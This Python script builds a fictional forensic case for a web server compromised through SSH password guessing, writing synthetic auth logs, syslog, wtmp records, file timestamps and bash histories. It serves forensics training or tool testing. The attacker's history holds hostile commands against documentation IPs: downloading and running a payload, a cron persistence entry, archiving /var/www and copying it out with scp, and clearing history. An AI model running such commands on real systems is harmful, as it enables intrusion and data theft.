"""Build the sample case `case/` from a scripted scenario.

The scenario is fictional (documentation IP ranges, made-up host). It is
generated, not captured, so anyone can rebuild the exact same evidence:

    python scripts/make_case.py

Story (all times UTC, 8 Dec 2026; the host clock is Asia/Dubai, UTC+4):
  21:02-21:09  SSH password guessing from 203.0.113.45
  21:09:52     password login succeeds for 'deploy'
  21:12        payload downloaded to /tmp/.x, made executable, run
  21:14        cron job added to run /tmp/.x every 5 minutes
  21:20        /var/www packed into /tmp/.w.tgz with sudo
  21:24        archive copied out with scp, then deleted
  21:26        'history -c' run, session ends 21:27
The server sets PROMPT_COMMAND='history -a', so bash writes each command to
~/.bash_history as soon as it runs. 'history -c' only empties the shell's
memory, which is why the attacker's commands are still on disk.
Around it: ordinary admin work by 'alice' and hourly system cron.
"""

from __future__ import annotations

import hashlib
import json
import random
import struct
from datetime import datetime, timedelta, timezone
from pathlib import Path
from zoneinfo import ZoneInfo

UTC = timezone.utc
HOST = "web01"
HOST_TZ = ZoneInfo("Asia/Dubai")
ROOT = Path(__file__).resolve().parent.parent / "case"
EV = ROOT / "evidence"
ATTACKER = "203.0.113.45"
DROP = "198.51.100.7"
ADMIN_IP = "10.0.0.5"


def T(h: int, m: int, s: int = 0, day: int = 8) -> datetime:
    return datetime(2026, 12, day, h, m, s, tzinfo=UTC)


def syslog_line(ts: datetime, prog: str, pid: int | None, msg: str) -> str:
    loc = ts.astimezone(HOST_TZ)
    head = f"{loc:%b} {loc.day:>2} {loc:%H:%M:%S} {HOST} {prog}"
    return f"{head}[{pid}]: {msg}" if pid else f"{head}: {msg}"


def build() -> None:
    rnd = random.Random(7)
    auth: list[tuple[datetime, str]] = []
    sys_: list[tuple[datetime, str]] = []

    # --- background: hourly cron from 7 Dec 00:00 to 9 Dec 06:00 UTC
    t = T(0, 0, 1, day=7)
    pid = 3000
    while t < T(6, 0, 1, day=9):
        pid += 7
        auth.append((t, syslog_line(t, "CRON", pid, "pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)")))
        sys_.append((t, syslog_line(t, "CRON", pid, "(root) CMD (cd / && run-parts --report /etc/cron.hourly)")))
        auth.append((t + timedelta(seconds=1), syslog_line(t + timedelta(seconds=1), "CRON", pid, "pam_unix(cron:session): session closed for user root")))
        t += timedelta(hours=1)

    # --- background: alice, the real admin
    for day, (h, m) in ((7, (6, 31)), (8, (6, 28))):
        ts = T(h, m, 12, day=day)
        auth.append((ts, syslog_line(ts, "sshd", 1100 + day, f"Accepted publickey for alice from {ADMIN_IP} port 52114 ssh2: ED25519 SHA256:Qm9vZ3l0ZXN0a2V5")))
        auth.append((ts + timedelta(seconds=1), syslog_line(ts + timedelta(seconds=1), "sshd", 1100 + day, "pam_unix(sshd:session): session opened for user alice(uid=1000) by (uid=0)")))
        s = ts + timedelta(minutes=2)
        auth.append((s, syslog_line(s, "sudo", None, "   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/apt-get update")))
        e = ts + timedelta(minutes=14)
        auth.append((e, syslog_line(e, "sshd", 1100 + day, "pam_unix(sshd:session): session closed for user alice")))

    # --- attack: password guessing
    users = ["root", "admin", "deploy", "test", "ubuntu", "deploy", "root", "oracle"]
    invalid = {"admin", "test", "ubuntu", "oracle"}
    ts = T(21, 2, 3)
    for i in range(42):
        u = users[i % len(users)]
        p = 40000 + rnd.randint(0, 20000)
        spid = 5200 + i
        if u in invalid:
            auth.append((ts, syslog_line(ts, "sshd", spid, f"Invalid user {u} from {ATTACKER} port {p}")))
            auth.append((ts + timedelta(seconds=2), syslog_line(ts + timedelta(seconds=2), "sshd", spid, f"Failed password for invalid user {u} from {ATTACKER} port {p} ssh2")))
        else:
            auth.append((ts + timedelta(seconds=2), syslog_line(ts + timedelta(seconds=2), "sshd", spid, f"Failed password for {u} from {ATTACKER} port {p} ssh2")))
        ts += timedelta(seconds=rnd.randint(8, 13))

    ok = T(21, 9, 52)
    auth.append((ok, syslog_line(ok, "sshd", 5301, f"Accepted password for deploy from {ATTACKER} port 51544 ssh2")))
    auth.append((ok + timedelta(seconds=1), syslog_line(ok + timedelta(seconds=1), "sshd", 5301, "pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)")))
    sd = T(21, 20, 0)
    auth.append((sd, syslog_line(sd, "sudo", None, "  deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/tar czf /tmp/.w.tgz /var/www")))
    end = T(21, 27, 4)
    auth.append((end, syslog_line(end, "sshd", 5301, "pam_unix(sshd:session): session closed for user deploy")))

    # --- persistence firing every 5 minutes after it was added
    t = T(21, 15, 1)
    while t < T(23, 0):
        pid += 3
        sys_.append((t, syslog_line(t, "CRON", pid, "(deploy) CMD (/tmp/.x >/dev/null 2>&1)")))
        t += timedelta(minutes=5)

    # --- deploy's bash history (HISTTIMEFORMAT was set on this server)
    hist = [
        (T(21, 10, 30), "id"),
        (T(21, 10, 41), "uname -a"),
        (T(21, 11, 5), "sudo -l"),
        (T(21, 12, 10), f"wget -q http://{DROP}/x.sh -O /tmp/.x"),
        (T(21, 12, 20), "chmod +x /tmp/.x"),
        (T(21, 12, 25), "/tmp/.x"),
        (T(21, 14, 0), "(crontab -l 2>/dev/null; echo '*/5 * * * * /tmp/.x >/dev/null 2>&1') | crontab -"),
        (T(21, 19, 58), "sudo tar czf /tmp/.w.tgz /var/www"),
        (T(21, 23, 40), f"scp /tmp/.w.tgz backup@{DROP}:/drop/"),
        (T(21, 26, 2), "rm -f /tmp/.w.tgz"),
        (T(21, 26, 30), "history -c"),
    ]
    alice_hist = [(T(6, 30, 40), "sudo apt-get update"), (T(6, 40, 2), "df -h"), (T(6, 41, 10), "exit")]

    # --- login records
    wtmp = [
        (7, "alice", "pts/0", ADMIN_IP, T(6, 28, 13)),
        (8, "", "pts/0", "", T(6, 42, 12)),
        (7, "deploy", "pts/1", ATTACKER, T(21, 9, 53)),
        (8, "", "pts/1", "", T(21, 27, 4)),
    ]

    # --- filesystem times (as fls -m would give): name, inode, mode, uid, size, a, m, c, b
    fs = [
        ("/var/www/html/index.php", 131201, "r/rrw-r--r--", 33, 4211, T(21, 20, 1), T(14, 2, 0, day=3), T(14, 2, 0, day=3), T(14, 2, 0, day=3)),
        ("/var/www/html/config.php", 131202, "r/rrw-r-----", 33, 902, T(21, 20, 1), T(14, 2, 0, day=3), T(14, 2, 0, day=3), T(14, 2, 0, day=3)),
        ("/tmp/.x", 262150, "r/rrwxr-xr-x", 1001, 18432, T(21, 12, 25), T(21, 12, 11), T(21, 12, 20), T(21, 12, 11)),
        ("/var/spool/cron/crontabs/deploy", 393221, "r/rrw-------", 1001, 41, T(21, 15, 1), T(21, 14, 0), T(21, 14, 0), T(21, 14, 0)),
        ("/tmp/.w.tgz (deleted)", 262151, "r/rrw-r--r--", 0, 0, T(21, 23, 41), T(21, 20, 6), T(21, 26, 2), T(21, 20, 0)),
        ("/home/deploy/.bash_history", 524301, "r/rrw-------", 1001, 408, T(21, 10, 0), T(21, 26, 30), T(21, 26, 30), T(9, 0, 0, day=1)),
        ("/home/alice/.bash_history", 524290, "r/rrw-------", 1000, 67, T(6, 28, 14), T(6, 42, 12), T(6, 42, 12), T(9, 0, 0, day=1)),
        ("/etc/passwd", 1310722, "r/rrw-r--r--", 0, 1622, T(21, 10, 30), T(9, 0, 0, day=1), T(9, 0, 0, day=1), T(9, 0, 0, day=1)),
    ]

    # ----------------------------------------------------------------- write
    for sub in ("var/log", "home/deploy", "home/alice", "fs"):
        (EV / sub).mkdir(parents=True, exist_ok=True)
    (EV / "var/log/auth.log").write_text("\n".join(l for _, l in sorted(auth, key=lambda x: x[0])) + "\n")
    (EV / "var/log/syslog").write_text("\n".join(l for _, l in sorted(sys_, key=lambda x: x[0])) + "\n")
    for path, items in (("home/deploy/.bash_history", hist), ("home/alice/.bash_history", alice_hist)):
        (EV / path).write_text("".join(f"#{int(ts.timestamp())}\n{cmd}\n" for ts, cmd in items))
    rec = struct.Struct("<h2xi32s4s32s256shhiii4i20x")
    blob = b""
    for i, (typ, user, tty, host, ts) in enumerate(wtmp):
        blob += rec.pack(typ, 5000 + i, tty.encode(), tty[-2:].encode(), user.encode(), host.encode(),
                         0, 0, 0, int(ts.timestamp()), 0, 0, 0, 0, 0)
    (EV / "var/log/wtmp").write_bytes(blob)
    (EV / "fs/body.txt").write_text("".join(
        f"0|{n}|{ino}|{mode}|{uid}|{uid}|{size}|{int(a.timestamp())}|{int(m.timestamp())}|{int(c.timestamp())}|{int(b.timestamp())}\n"
        for n, ino, mode, uid, size, a, m, c, b in fs))

    arts = [
        {"path": "var/log/auth.log", "type": "syslog", "year": 2026, "tz": "Asia/Dubai"},
        {"path": "var/log/syslog", "type": "syslog", "year": 2026, "tz": "Asia/Dubai"},
        {"path": "var/log/wtmp", "type": "wtmp"},
        {"path": "home/deploy/.bash_history", "type": "bash_history", "user": "deploy"},
        {"path": "home/alice/.bash_history", "type": "bash_history", "user": "alice"},
        {"path": "fs/body.txt", "type": "body"},
    ]
    for a in arts:
        a["sha256"] = hashlib.sha256((EV / a["path"]).read_bytes()).hexdigest()
    (ROOT / "case.json").write_text(json.dumps({
        "name": "web01 compromise (sample)",
        "host_tz": "Asia/Dubai",
        "notes": "Fictional case generated by scripts/make_case.py. IPs are from documentation ranges. Host has HISTTIMEFORMAT set and PROMPT_COMMAND='history -a' in /etc/profile.d/history.sh.",
        "artifacts": arts,
    }, indent=2) + "\n")
    print(f"case written to {ROOT}")


if __name__ == "__main__":
    build()
